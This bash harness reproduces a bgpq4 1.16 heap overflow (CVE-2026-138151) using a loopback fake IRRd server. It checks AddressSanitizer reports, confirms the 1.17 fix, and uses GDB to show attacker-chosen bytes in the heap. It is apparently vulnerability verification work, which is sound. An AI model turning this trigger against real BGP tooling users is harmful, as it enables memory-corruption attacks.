#!/usr/bin/env bash
# Replays CVE-2026-138151 through the pinned bgpq4 client against a
# loopback-only fake IRRd. No external systems are contacted.
set -u
here=$(cd "$(dirname "$0")/.." && pwd)
cd "$here"
ev=evidence
mkdir -p "$ev"
pass=0
fail=0
ck() {
    if eval "$2"; then echo "PASS $1"; pass=$((pass+1)); else echo "FAIL $1"; fail=$((fail+1)); fi
}
port() {
    python3 -c 'import socket;s=socket.socket();s.bind(("127.0.0.1",0));print(s.getsockname()[1]);s.close()'
}
run_wire() {
    # bin mode marker log
    local p
    p=$(port)
    python3 harness/fake_irrd.py "$p" "$2" "$3" > "$4.server" 2>&1 &
    local srv=$!
    sleep 0.4
    ASAN_OPTIONS='detect_leaks=0:halt_on_error=1:symbolize=1' "$1" \
        -h "127.0.0.1:$p" -S TEST AS-W382 > "$4" 2>&1
    echo $? > "$4.rc"
    wait "$srv" 2>/dev/null || true
}
run_gdb() {
    # marker log
    local p gdbcmd
    p=$(port)
    python3 harness/fake_irrd.py "$p" wrap "$1" > "$2.server" 2>&1 &
    local srv=$!
    sleep 0.4
    gdbcmd="$ev/gdb-$1.cmd"
    cat > "$gdbcmd" <<EOF
set pagination off
set confirm off
break expander.c:754
run -h 127.0.0.1:$p -S TEST AS-W382
tbreak *(\$pc + 0x35)
continue
printf "RECVPTR=%p\\n", recvbuffer
x/48xb recvbuffer
bt 3
quit
EOF
    gdb -q -batch -x "$gdbcmd" build/nofortify/bgpq4-1.16/bgpq4 > "$2" 2>&1
    echo $? > "$2.rc"
    wait "$srv" 2>/dev/null || true
}

echo "== pins =="
ck pins "sha256sum -c PINS.sha256"
echo "== builds =="
ck vuln-asan-built "test -x build/bgpq4-1.16/bgpq4"
ck fixed-asan-built "test -x build/bgpq4-1.17/bgpq4"
ck plain-nofortify-built "test -x build/nofortify/bgpq4-1.16/bgpq4"

echo "== real loopback wire =="
run_wire build/bgpq4-1.16/bgpq4 wrap TAUF "$ev/vuln-wrap-asan"
ck vuln-wrap-asan-report "grep -q 'AddressSanitizer: heap-buffer-overflow' $ev/vuln-wrap-asan"
ck vuln-wrap-write-size "grep -q 'WRITE of size 234' $ev/vuln-wrap-asan"
ck vuln-wrap-one-byte-region "grep -q '0 bytes after 1-byte region' $ev/vuln-wrap-asan"
ck vuln-wrap-malloc-site "grep -q 'expander.c:728' $ev/vuln-wrap-asan"
ck vuln-wrap-copy-site "grep -q 'expander.c:753' $ev/vuln-wrap-asan"
ck vuln-wrap-server-sent-attack "grep -q 'ATTACK_REPLY=' $ev/vuln-wrap-asan.server"

run_wire build/bgpq4-1.17/bgpq4 wrap TAUF "$ev/fixed-wrap-asan"
ck fixed-wrap-rejects "grep -q 'A-code length 18446744073709551615 invalid or too large' $ev/fixed-wrap-asan"
ck fixed-wrap-no-asan "! grep -q AddressSanitizer $ev/fixed-wrap-asan"

run_wire build/bgpq4-1.16/bgpq4 safe TAUF "$ev/vuln-safe-asan"
ck safe-vuln-no-asan "! grep -q AddressSanitizer $ev/vuln-safe-asan"
run_wire build/bgpq4-1.17/bgpq4 safe TAUF "$ev/fixed-safe-asan"
ck safe-fixed-no-asan "! grep -q AddressSanitizer $ev/fixed-safe-asan"

echo "== chosen bytes in live heap (plain non-fortified build, GDB) =="
run_gdb TAUF "$ev/gdb-tauf"
ck gdb-tauf-stop "grep -q 'RECVPTR=' $ev/gdb-tauf"
ck gdb-tauf-chosen "test \$(grep -c '0x54[[:space:]]0x41[[:space:]]0x55[[:space:]]0x46' $ev/gdb-tauf) -ge 4"
run_gdb ABCD "$ev/gdb-abcd"
ck gdb-abcd-chosen "test \$(grep -c '0x41[[:space:]]0x42[[:space:]]0x43[[:space:]]0x44' $ev/gdb-abcd) -ge 4"
ck gdb-abcd-distinct "! grep -q '0x54[[:space:]]0x41[[:space:]]0x55[[:space:]]0x46' $ev/gdb-abcd"

echo "RUN_ALL_OK $pass PASS / $fail FAIL"
test "$fail" -eq 0
